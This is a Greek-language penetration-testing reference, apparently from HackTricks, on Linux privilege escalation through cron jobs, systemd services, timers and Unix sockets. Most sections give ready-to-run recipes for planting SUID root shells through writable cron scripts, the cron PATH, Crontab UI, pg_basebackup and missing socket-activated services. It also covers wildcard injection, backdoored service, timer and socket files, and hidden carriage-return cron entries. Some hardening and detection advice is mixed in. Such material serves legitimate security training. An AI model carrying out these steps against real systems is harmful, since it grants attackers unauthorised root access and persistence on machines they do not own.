## <span class="translation-source-anchor" id="προγραμματισμένες-εργασίεςcron"></span><span class="translation-source-anchor" id="scheduledcron-jobs"></span>Προγραμματισμένες εργασίες/Cron jobs

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-που-εκτελείται-ως-root--privesc-μέσω-web-based-scheduler"></span><span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI (alseambusher) που εκτελείται ως root – κλιμάκωση προνομίων μέσω web scheduler

Αν ένα web panel «Crontab UI» (alseambusher/crontab-ui) εκτελείται ως root και ακούει μόνο στη διεύθυνση loopback, μπορείτε παρ’ όλα αυτά να αποκτήσετε πρόσβαση μέσω τοπικού SSH port-forwarding και να δημιουργήσετε μια εργασία με αυξημένα προνόμια για να κλιμακώσετε τα δικαιώματά σας.<sup>[[1]](#references)[[4]](#references)</sup>

Τυπική ακολουθία
- Εντοπίστε τη θύρα που ακούει μόνο στο loopback (π.χ. 127.0.0.1:8000) και το Basic-Auth realm μέσω `ss -ntlp` / `curl -v localhost:8000`
- Βρείτε διαπιστευτήρια σε λειτουργικά αρχεία:
  - Αντίγραφα ασφαλείας/scripts με `zip -P <password>`
  - systemd unit που εκθέτει τα `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Δημιουργήστε το tunnel και συνδεθείτε:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Δημιουργήστε μια εργασία με υψηλά προνόμια και εκτελέστε την αμέσως (δημιουργεί ένα SUID shell):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Χρησιμοποιήστε το:
```bash
/tmp/rootshell -p   # root shell
```

Θωράκιση
- Μην εκτελείτε το Crontab UI ως root· περιορίστε το σε έναν αποκλειστικό χρήστη με τα ελάχιστα απαραίτητα δικαιώματα
- Δεσμεύστε το στο localhost και περιορίστε επιπλέον την πρόσβαση μέσω firewall/VPN· μην επαναχρησιμοποιείτε κωδικούς πρόσβασης
- Αποφύγετε την ενσωμάτωση μυστικών σε αρχεία unit· χρησιμοποιήστε αποθετήρια μυστικών ή EnvironmentFile προσβάσιμο μόνο από τον root
- Ενεργοποιήστε τον έλεγχο και την καταγραφή για εκτελέσεις εργασιών κατ’ απαίτηση

Ελέγξτε αν κάποια προγραμματισμένη εργασία είναι ευάλωτη. Ίσως μπορείτε να εκμεταλλευτείτε ένα script που εκτελείται από τον root (ευπάθεια wildcard; μπορείτε να τροποποιήσετε αρχεία που χρησιμοποιεί ο root; να χρησιμοποιήσετε symlinks; να δημιουργήσετε συγκεκριμένα αρχεία στον κατάλογο που χρησιμοποιεί ο root;).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Αν χρησιμοποιείται το `run-parts`, ελέγξτε ποια ονόματα θα εκτελεστούν πράγματι:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

Αυτό αποτρέπει τα ψευδώς θετικά αποτελέσματα. Ένας εγγράψιμος κατάλογος περιοδικής εκτέλεσης είναι χρήσιμος μόνο αν το όνομα αρχείου του payload σας συμμορφώνεται με τους τοπικούς κανόνες του `run-parts`.

### <span class="translation-source-anchor" id="cron-path"></span>Διαδρομή Cron

Για παράδειγμα, μέσα στο _/etc/crontab_ μπορείτε να βρείτε το PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Σημειώστε ότι ο χρήστης "user" έχει δικαιώματα εγγραφής στο /home/user_)

Αν, μέσα σε αυτό το crontab, ο χρήστης root προσπαθήσει να εκτελέσει κάποια εντολή ή κάποιο script χωρίς να ορίσει τη διαδρομή. Για παράδειγμα: _\* \* \* \* root overwrite.sh_\
Τότε, μπορείτε να αποκτήσετε root shell χρησιμοποιώντας:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-που-χρησιμοποιεί-script-με-wildcard-wildcard-injection"></span><span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron που χρησιμοποιεί script με χαρακτήρα μπαλαντέρ (Wildcard Injection)

Αν ένα script που εκτελείται από τον root περιέχει έναν χαρακτήρα «**\***» μέσα σε μια εντολή, θα μπορούσατε να το εκμεταλλευτείτε για να προκαλέσετε απρόβλεπτη συμπεριφορά (όπως privesc). Παράδειγμα:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Αν πριν από τον χαρακτήρα μπαλαντέρ υπάρχει μια διαδρομή όπως** _**/some/path/\***_ **, δεν είναι ευάλωτος (ούτε καν ο** _**./\***_ **είναι).**

Διαβάστε την ακόλουθη σελίδα για περισσότερες τεχνικές εκμετάλλευσης χαρακτήρων μπαλαντέρ:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="έγχυση-αριθμητικής-επέκτασης-bash-σε-cron-parsers-αρχείων-καταγραφής"></span><span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Έγχυση μέσω αριθμητικής επέκτασης του Bash σε αναλυτές αρχείων καταγραφής cron

Η αριθμητική του Bash μπορεί να ερμηνεύσει μη έμπιστο κείμενο ως έκφραση. Σε επηρεαζόμενα περιβάλλοντα του Bash, ένας δείκτης πίνακα μέσα σε αυτή την έκφραση μπορεί να αξιολογήσει μια υποκατάσταση εντολής. Αν ένας προνομιούχος αναλυτής που εκτελείται μέσω cron τοποθετήσει κείμενο αρχείου καταγραφής ελεγχόμενο από επιτιθέμενο σε μια τέτοια αριθμητική σύγκριση, η υποκατάσταση μπορεί να εκτελεστεί με την ταυτότητα του αναλυτή.<sup>[[22]](#references)</sup> Αυτό εξαρτάται από την ακριβή έκφραση και την έκδοση του Bash· μια απλή συμβολοσειρά `$(...)0` σε μια μεταβλητή που έχει υποστεί επέκταση δεν αποτελεί, από μόνη της, αξιόπιστη απόδειξη επαναξιολόγησης.

Η είσοδος μπορεί επίσης να προέρχεται από μεταδεδομένα αρχείου ή από άλλο πεδίο που διαβάζεται από τοποθεσία στην οποία μπορεί να γράψει ένας χρήστης. Για παράδειγμα, ένα προνομιούχο σενάριο εκκαθάρισης που διαβάζει την ετικέτα `Producer` μιας εικόνας και τη συγκρίνει με `[[ "$producer" -eq "expected" ]]` εκτελεί αριθμητική σύγκριση, παρότι η μεταβλητή βρίσκεται μέσα σε εισαγωγικά. Ελέγξτε με ποια ταυτότητα εκτελείται η προγραμματισμένη εργασία, ποια αρχεία μπορούν να παρέχουν την ετικέτα, τυχόν μετασχηματισμούς πριν από τη σύγκριση και την ακριβή συμπεριφορά του Bash. Για ετικέτες κειμένου, χρησιμοποιήστε σύγκριση συμβολοσειρών· για αριθμούς, επαληθεύστε ότι η είσοδος αποτελείται από δεκαδικά ψηφία πριν από την αριθμητική πράξη. Δείτε τους [κανόνες αριθμητικής του Bash](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Τυπικό ευάλωτο μοτίβο:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Ασφαλής τοπική δοκιμή της συμπεριφοράς του μηχανισμού δεικτοδότησης πίνακα (χωρίς προνομιούχα διεργασία ή τροποποίηση αρχείων):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Εντοπίστε το πραγματικό προγραμματισμένο script και την ακριβή διαδρομή εισόδου που ανοίγει. Ακόμη και όταν το ίδιο το αρχείο καταγραφής δεν είναι εγγράψιμο, ένας χρήστης που μπορεί να γράψει στον γονικό κατάλογό του και να τον διασχίσει, εφόσον αυτός δεν έχει sticky bit, ενδέχεται να μπορεί να αντικαταστήσει την καταχώρισή του στον κατάλογο· το `namei -l` βοηθά να διακρίνετε αυτά τα δικαιώματα. Μια διαφορετική εγγράψιμη διαδρομή αρχείου καταγραφής, ένας μη αναγνώσιμος scheduler ή ένας parser που δεν αξιολογεί ποτέ αυτό το πεδίο ως αριθμητική έκφραση Bash δεν τεκμηριώνει αυτή τη διαδρομή εκμετάλλευσης.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Αντικατάσταση cron script και symlink

Αν **μπορείτε να τροποποιήσετε ένα cron script** που εκτελείται από τον root, μπορείτε να αποκτήσετε shell πολύ εύκολα:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Αν το script που εκτελείται από τον root χρησιμοποιεί έναν **κατάλογο στον οποίο έχετε πλήρη πρόσβαση**, ίσως θα ήταν χρήσιμο να διαγράψετε αυτόν τον φάκελο και να **δημιουργήσετε στη θέση του έναν συμβολικό σύνδεσμο προς έναν άλλο φάκελο** που περιέχει ένα script το οποίο ελέγχετε.

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="επικύρωση-symlink-και-ασφαλέστερος-χειρισμός-αρχείων"></span><span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Έλεγχος συμβολικών συνδέσμων και ασφαλέστερος χειρισμός αρχείων

Κατά την εξέταση προνομιούχων scripts ή εκτελέσιμων αρχείων που διαβάζουν ή γράφουν αρχεία μέσω διαδρομής, ελέγξτε πώς αντιμετωπίζονται οι σύνδεσμοι:

- Η `stat()` ακολουθεί έναν συμβολικό σύνδεσμο και επιστρέφει τα μεταδεδομένα του αρχείου προορισμού.
- Η `lstat()` επιστρέφει τα μεταδεδομένα του ίδιου του συνδέσμου.
- Οι `readlink -f` και `namei -l` βοηθούν στον προσδιορισμό του τελικού προορισμού και εμφανίζουν τα δικαιώματα κάθε στοιχείου της διαδρομής.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Για τους υπεύθυνους άμυνας/προγραμματιστές, ασφαλέστερες πρακτικές απέναντι σε τεχνάσματα με symlink περιλαμβάνουν:

- `O_EXCL` με `O_CREAT`: αποτυχία αν η διαδρομή υπάρχει ήδη (εμποδίζει συνδέσμους/αρχεία που έχει δημιουργήσει εκ των προτέρων ο επιτιθέμενος).
- `openat()`: εκτέλεση λειτουργιών σε σχέση με έναν αξιόπιστο περιγραφέα αρχείου καταλόγου.
- `mkstemp()`: ατομική δημιουργία προσωρινών αρχείων με ασφαλή δικαιώματα.

### <span class="translation-source-anchor" id="προσαρμοσμένα-υπογεγραμμένα-cron-binaries-με-εγγράψιμα-payloads"></span><span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Δυαδικά αρχεία cron με προσαρμοσμένη υπογραφή και εγγράψιμο περιεχόμενο
Ένας απλός χρήστης που μπορεί να τροποποιήσει το συγκεκριμένο δυαδικό αρχείο που εκτελεί μια εργασία cron του root ενδέχεται να παραβιάσει ένα όριο δικαιωμάτων, αλλά ένας προσαρμοσμένος έλεγχος υπογραφής μπορεί να απορρίψει ένα μη υπογεγραμμένο αρχείο αντικατάστασης. Στην τεκμηριωμένη περίπτωση, το αρχείο ELF ανήκε στον root και είχε δικαιώματα `0760`, επιτρέποντας σε ένα μέλος της ομάδας του να το τροποποιήσει, ενώ ο ιδιοκτήτης root μπορούσε να το εκτελέσει. Ένα ορατό ίχνος διεργασιών έδειξε το `objcopy` να εξάγει την ενότητα `.text_sig` πριν η εργασία εκτελέσει το δυαδικό αρχείο· το πλήρες script επαλήθευσης δεν ήταν αναγνώσιμο.<sup>[[2]](#references)</sup>

Το αρχείο αντικατάστασης που λειτούργησε είχε υπογραφεί με ιδιωτικό υλικό υπογραφής που είχε διαρρεύσει, χρησιμοποιώντας ένα εργαλείο υπογραφής ELF. Η [τεκμηρίωση της μορφής του](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) περιγράφει μια ενότητα υπογραφής που προκύπτει από την `.text` του εκτελέσιμου αρχείου. Δεν έχει αποδειχθεί ότι η απλή προσθήκη ενός πιστοποιητικού ή μιας συμβολοσειράς που ταιριάζει στην `.text_sig` ικανοποιεί τον μη ορατό μηχανισμό επαλήθευσης. Ελέγξτε την πραγματική προγραμματισμένη διαδρομή, την πραγματική δυνατότητα εγγραφής, την εκτέλεση από τον root και την πολιτική επαλήθευσης προτού συμπεράνετε ότι ένα εγγράψιμο υπογεγραμμένο δυαδικό αρχείο μπορεί να αξιοποιηθεί. Μια ενότητα `.text_sig` από μόνη της αποτελεί μόνο ένδειξη προς διερεύνηση.

### <span class="translation-source-anchor" id="συχνές-cron-jobs"></span><span class="translation-source-anchor" id="frequent-cron-jobs"></span>Συχνές εργασίες cron

Μπορείτε να παρακολουθείτε τις διεργασίες για να εντοπίσετε εκείνες που εκτελούνται κάθε 1, 2 ή 5 λεπτά. Ίσως μπορέσετε να το εκμεταλλευτείτε και να κλιμακώσετε τα δικαιώματά σας.

Για παράδειγμα, για να **παρακολουθείτε κάθε 0,1 δευτ. επί 1 λεπτό**, να **ταξινομήσετε με βάση τις εντολές που εκτελέστηκαν λιγότερες φορές** και να διαγράψετε τις εντολές που εκτελέστηκαν τις περισσότερες φορές, μπορείτε να κάνετε τα εξής:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Μπορείτε επίσης να χρησιμοποιήσετε το** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (θα παρακολουθεί και θα καταγράφει κάθε διεργασία που ξεκινά).

### <span class="translation-source-anchor" id="αντίγραφα-ασφαλείας-root-που-διατηρούν-τα-bit-mode-που-όρισε-ο-attacker-pg_basebackup"></span><span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Αντίγραφα ασφαλείας που δημιουργούνται από τον root και διατηρούν τα mode bits που έχει ορίσει ο επιτιθέμενος (pg_basebackup)

Αν ένα cron job που εκτελείται ως root καλεί το `pg_basebackup` (ή οποιαδήποτε αναδρομική αντιγραφή) για έναν κατάλογο βάσης δεδομένων στον οποίο μπορείτε να γράψετε, μπορείτε να τοποθετήσετε ένα **SUID/SGID εκτελέσιμο** που θα αντιγραφεί ξανά ως **root:root**, με τα ίδια mode bits, στον κατάλογο του αντιγράφου ασφαλείας.<sup>[[26]](#references)</sup>

Τυπική διαδικασία εντοπισμού (ως χρήστης βάσης δεδομένων με περιορισμένα δικαιώματα):
- Χρησιμοποιήστε το `pspy` για να εντοπίσετε ένα cron job που εκτελείται ως root και καλεί, για παράδειγμα, `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` κάθε λεπτό.
- Επιβεβαιώστε ότι μπορείτε να γράψετε στον κατάλογο του αρχικού cluster (π.χ. `/var/lib/postgresql/14/main`) και ότι ο κατάλογος προορισμού (`/opt/backups/current`) περιέρχεται στην ιδιοκτησία του root μετά την εκτέλεση του job.

Εκμετάλλευση:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Αυτό λειτουργεί επειδή το `pg_basebackup` διατηρεί τα bits δικαιωμάτων των αρχείων κατά την αντιγραφή του cluster· όταν εκτελείται από τον root, τα αρχεία στον προορισμό αποκτούν **ιδιοκτησία root + SUID/SGID επιλεγμένα από τον επιτιθέμενο**. Κάθε παρόμοια ρουτίνα δημιουργίας αντιγράφων ασφαλείας ή αντιγραφής με αυξημένα προνόμια, η οποία διατηρεί τα δικαιώματα και γράφει σε τοποθεσία όπου επιτρέπεται η εκτέλεση, είναι ευάλωτη.

### <span class="translation-source-anchor" id="αόρατα-cron-jobs"></span><span class="translation-source-anchor" id="invisible-cron-jobs"></span>Αόρατες εργασίες cron

Είναι δυνατό να δημιουργηθεί μια εργασία cron **τοποθετώντας έναν χαρακτήρα επαναφοράς στην αρχή της γραμμής μετά από ένα σχόλιο** (χωρίς χαρακτήρα νέας γραμμής), και η εργασία cron θα λειτουργεί. Παράδειγμα (προσέξτε τον χαρακτήρα επαναφοράς στην αρχή της γραμμής):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Για να εντοπίσετε αυτού του είδους τη διακριτική καταχώριση, εξετάστε τα αρχεία cron με εργαλεία που εμφανίζουν τους χαρακτήρες ελέγχου:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Υπηρεσίες

### <span class="translation-source-anchor" id="εγγράψιμα-αρχεία-service"></span><span class="translation-source-anchor" id="writable-service-files"></span>Αρχεία _.service_ με δικαίωμα εγγραφής

Ελέγξτε αν μπορείτε να γράψετε σε κάποιο αρχείο `.service`. Αν μπορείτε, **θα μπορούσατε να το τροποποιήσετε** ώστε να **εκτελεί** το **backdoor σας όταν** η υπηρεσία **εκκινείται**, **επανεκκινείται** ή **σταματά** (ίσως χρειαστεί να περιμένετε μέχρι να επανεκκινηθεί το μηχάνημα).\
Για παράδειγμα, προσθέστε το backdoor σας μέσα στο αρχείο .service με **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="εγγράψιμα-δυαδικά-αρχεία-υπηρεσιών"></span><span class="translation-source-anchor" id="writable-service-binaries"></span>Εκτελέσιμα αρχεία υπηρεσιών με δικαίωμα εγγραφής

Λάβετε υπόψη ότι, αν έχετε **δικαιώματα εγγραφής σε εκτελέσιμα αρχεία που εκτελούνται από υπηρεσίες**, μπορείτε να τα τροποποιήσετε ώστε να περιέχουν backdoors. Έτσι, όταν οι υπηρεσίες εκτελεστούν ξανά, θα εκτελεστούν και τα backdoors.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd PATH - Σχετικές διαδρομές

Μπορείτε να δείτε το PATH που χρησιμοποιεί το **systemd** με:

```bash
systemctl show-environment
```

Αν διαπιστώσετε ότι μπορείτε να **γράψετε** σε οποιονδήποτε από τους φακέλους της διαδρομής, ίσως μπορέσετε να **κλιμακώσετε τα προνόμιά σας**. Πρέπει να αναζητήσετε **σχετικές διαδρομές που χρησιμοποιούνται σε αρχεία ρυθμίσεων υπηρεσιών**, όπως:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Στη συνέχεια, δημιουργήστε ένα **εκτελέσιμο** με το **ίδιο όνομα με το εκτελέσιμο αρχείο που καθορίζεται με σχετική διαδρομή** μέσα στον κατάλογο του systemd PATH στον οποίο μπορείτε να γράψετε. Όταν ζητηθεί από την υπηρεσία να εκτελέσει την ευάλωτη ενέργεια (**Start**, **Stop**, **Reload**), **θα εκτελεστεί το backdoor σας** (οι χρήστες χωρίς προνόμια συνήθως δεν μπορούν να ξεκινήσουν ή να σταματήσουν υπηρεσίες, αλλά ελέγξτε αν μπορείτε με `sudo -l`).

**Μάθετε περισσότερα για τις υπηρεσίες με την εντολή `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Χρονοδιακόπτες**

Οι **χρονοδιακόπτες** είναι αρχεία μονάδων systemd των οποίων το όνομα τελειώνει σε `**.timer**` και ελέγχουν αρχεία `**.service**` ή συμβάντα. Οι **χρονοδιακόπτες** μπορούν να χρησιμοποιηθούν ως εναλλακτική του cron, καθώς διαθέτουν ενσωματωμένη υποστήριξη για συμβάντα ημερολογιακού και μονοτονικού χρόνου και μπορούν να εκτελούνται ασύγχρονα.

Μπορείτε να απαριθμήσετε όλους τους χρονοδιακόπτες με:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="εγγράψιμα-timers"></span><span class="translation-source-anchor" id="writable-timers"></span>Χρονοδιακόπτες με δυνατότητα εγγραφής

Αν μπορείτε να τροποποιήσετε έναν χρονοδιακόπτη, μπορείτε να τον κάνετε να εκτελεί υπάρχουσες μονάδες systemd.unit (όπως μια `.service` ή μια `.target`).

```bash
Unit=backdoor.service
```

Στην τεκμηρίωση μπορείτε να διαβάσετε τι είναι το Unit:

> Η μονάδα που θα ενεργοποιηθεί όταν λήξει αυτός ο timer. Το όρισμα είναι ένα όνομα μονάδας, του οποίου η κατάληξη δεν είναι «.timer». Αν δεν καθοριστεί, η τιμή αυτή είναι από προεπιλογή ένα service που έχει το ίδιο όνομα με τη μονάδα timer, εκτός από την κατάληξη. (Βλ. παραπάνω.) Συνιστάται το όνομα της μονάδας που ενεργοποιείται και το όνομα της μονάδας timer να είναι πανομοιότυπα, εκτός από την κατάληξη.

Επομένως, για να εκμεταλλευτείτε αυτό το δικαίωμα, θα πρέπει:

- Να βρείτε κάποια μονάδα systemd (όπως ένα `.service`) που **εκτελεί ένα δυαδικό αρχείο στο οποίο μπορείτε να γράψετε**
- Να βρείτε κάποια μονάδα systemd που **εκτελεί μια σχετική διαδρομή** και να έχετε **δικαιώματα εγγραφής** στο **systemd PATH** (ώστε να υποδυθείτε αυτό το εκτελέσιμο αρχείο)

**Μάθετε περισσότερα για τους timers με την εντολή `man systemd.timer`.**

### <span class="translation-source-anchor" id="ενεργοποίηση-χρονοδιακόπτη"></span><span class="translation-source-anchor" id="enabling-timer"></span>**Ενεργοποίηση Timer**

Για να ενεργοποιήσετε έναν timer, χρειάζεστε δικαιώματα root και πρέπει να εκτελέσετε:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Σημειώστε ότι ο **timer** **ενεργοποιείται** με τη δημιουργία ενός symlink προς αυτόν στο `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## Sockets

Τα Unix Domain Sockets (UDS) επιτρέπουν την **επικοινωνία μεταξύ διεργασιών** στο ίδιο ή σε διαφορετικά μηχανήματα, στο πλαίσιο μοντέλων client-server. Χρησιμοποιούν τυπικά αρχεία Unix descriptors για την επικοινωνία μεταξύ υπολογιστών και ρυθμίζονται μέσω αρχείων `.socket`.<sup>[[14]](#references)</sup>

Τα sockets μπορούν να ρυθμιστούν χρησιμοποιώντας αρχεία `.socket`.

**Μάθετε περισσότερα για τα sockets με την εντολή `man systemd.socket`.** Μέσα σε αυτό το αρχείο μπορούν να ρυθμιστούν αρκετές ενδιαφέρουσες παράμετροι:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Αυτές οι επιλογές διαφέρουν μεταξύ τους, αλλά, συνοπτικά, **καθορίζουν πού θα ακούει** το socket (τη διαδρομή του αρχείου socket AF_UNIX, τη διεύθυνση IPv4/6 και/ή τον αριθμό θύρας όπου θα ακούει κ.λπ.)
- `Accept`: Δέχεται μια τιμή boolean. Αν είναι **true**, **δημιουργείται ένα στιγμιότυπο της υπηρεσίας για κάθε εισερχόμενη σύνδεση** και του μεταβιβάζεται μόνο το socket της σύνδεσης. Αν είναι **false**, τα ίδια τα sockets που ακούν **μεταβιβάζονται στη μονάδα υπηρεσίας που εκκινείται** και δημιουργείται μόνο μία μονάδα υπηρεσίας για όλες τις συνδέσεις. Αυτή η τιμή αγνοείται για datagram sockets και FIFOs, όπου μία μόνο μονάδα υπηρεσίας χειρίζεται άνευ όρων όλη την εισερχόμενη κίνηση. **Η προεπιλογή είναι false**. Για λόγους απόδοσης, συνιστάται τα νέα daemons να γράφονται μόνο με τρόπο κατάλληλο για `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: Δέχονται μία ή περισσότερες γραμμές εντολών, οι οποίες **εκτελούνται πριν** ή **μετά** τη **δημιουργία** και τη δέσμευση των **sockets**/FIFOs που ακούν, αντίστοιχα. Το πρώτο token της γραμμής εντολών πρέπει να είναι μια απόλυτη διαδρομή αρχείου, ακολουθούμενη από ορίσματα για τη διεργασία.
- `ExecStopPre`, `ExecStopPost`: Πρόσθετες **εντολές** που **εκτελούνται πριν** ή **μετά** το **κλείσιμο** και την αφαίρεση των **sockets**/FIFOs που ακούν, αντίστοιχα.
- `Service`: Καθορίζει το όνομα της μονάδας **υπηρεσίας** που θα **ενεργοποιηθεί** από **εισερχόμενη κίνηση**. Αυτή η ρύθμιση επιτρέπεται μόνο για sockets με Accept=no. Από προεπιλογή, χρησιμοποιείται η υπηρεσία που έχει το ίδιο όνομα με το socket (με αντικατάσταση της κατάληξης). Στις περισσότερες περιπτώσεις, δεν θα πρέπει να είναι απαραίτητη η χρήση αυτής της επιλογής.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Εγγράψιμα αρχεία .socket

Αν βρείτε ένα **εγγράψιμο** αρχείο `.socket`, μπορείτε **να προσθέσετε** στην αρχή της ενότητας `[Socket]` κάτι όπως: `ExecStartPre=/home/kali/sys/backdoor` και το backdoor θα εκτελεστεί πριν δημιουργηθεί το socket. Επομένως, **πιθανότατα θα χρειαστεί να περιμένετε μέχρι να επανεκκινηθεί το μηχάνημα.**\
_Σημειώστε ότι το σύστημα πρέπει να χρησιμοποιεί τη ρύθμιση αυτού του αρχείου socket, διαφορετικά το backdoor δεν θα εκτελεστεί_

### <span class="translation-source-anchor" id="ενεργοποίηση-socket--εγγράψιμη-διαδρομή-unit-δημιουργία-ανύπαρκτης-υπηρεσίας"></span><span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Ενεργοποίηση socket + εγγράψιμη διαδρομή μονάδων (δημιουργία υπηρεσίας που λείπει)

Μια άλλη εσφαλμένη ρύθμιση με σοβαρές επιπτώσεις είναι η εξής:

- μια μονάδα socket με `Accept=no` και `Service=<name>.service`
- η μονάδα υπηρεσίας στην οποία γίνεται αναφορά λείπει
- ένας επιτιθέμενος μπορεί να γράψει στον κατάλογο `/etc/systemd/system` (ή σε άλλη διαδρομή αναζήτησης μονάδων)

Σε αυτή την περίπτωση, ο επιτιθέμενος μπορεί να δημιουργήσει το `<name>.service` και έπειτα να προκαλέσει κίνηση προς το socket, ώστε το systemd να φορτώσει και να εκτελέσει τη νέα υπηρεσία ως root.

Συνοπτική διαδικασία:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Εγγράψιμα sockets

Αν **εντοπίσετε κάποιο εγγράψιμο socket** (_τώρα μιλάμε για Unix Sockets και όχι για τα αρχεία διαμόρφωσης `.socket`_), τότε **μπορείτε να επικοινωνήσετε** με αυτό το socket και ίσως να εκμεταλλευτείτε κάποια ευπάθεια.

### <span class="translation-source-anchor" id="απαρίθμηση-unix-sockets"></span><span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Απαριθμήστε τα Unix Sockets

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Ακατέργαστη σύνδεση

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Παράδειγμα εκμετάλλευσης:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### HTTP sockets

Σημειώστε ότι ενδέχεται να υπάρχουν **sockets που δέχονται αιτήματα HTTP** (_δεν αναφέρομαι σε αρχεία .socket, αλλά στα αρχεία που λειτουργούν ως unix sockets_). Μπορείτε να το ελέγξετε με:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Αν το socket **απαντά με ένα αίτημα HTTP**, τότε μπορείτε να **επικοινωνήσετε** μαζί του και ίσως να **εκμεταλλευτείτε κάποια ευπάθεια**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Εγγράψιμο Docker Socket

Το Docker socket, που συχνά βρίσκεται στο `/var/run/docker.sock`, είναι ένα κρίσιμο αρχείο που πρέπει να προστατεύεται. Από προεπιλογή, ο χρήστης `root` και τα μέλη της ομάδας `docker` έχουν δικαίωμα εγγραφής σε αυτό. Η δυνατότητα εγγραφής σε αυτό το socket μπορεί να οδηγήσει σε κλιμάκωση προνομίων. Ακολουθεί μια ανάλυση του τρόπου με τον οποίο μπορεί να γίνει αυτό, καθώς και εναλλακτικών μεθόδων αν το Docker CLI δεν είναι διαθέσιμο.

#### <span class="translation-source-anchor" id="κλιμάκωση-προνομίων-με-docker-cli"></span><span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Κλιμάκωση προνομίων με το Docker CLI**

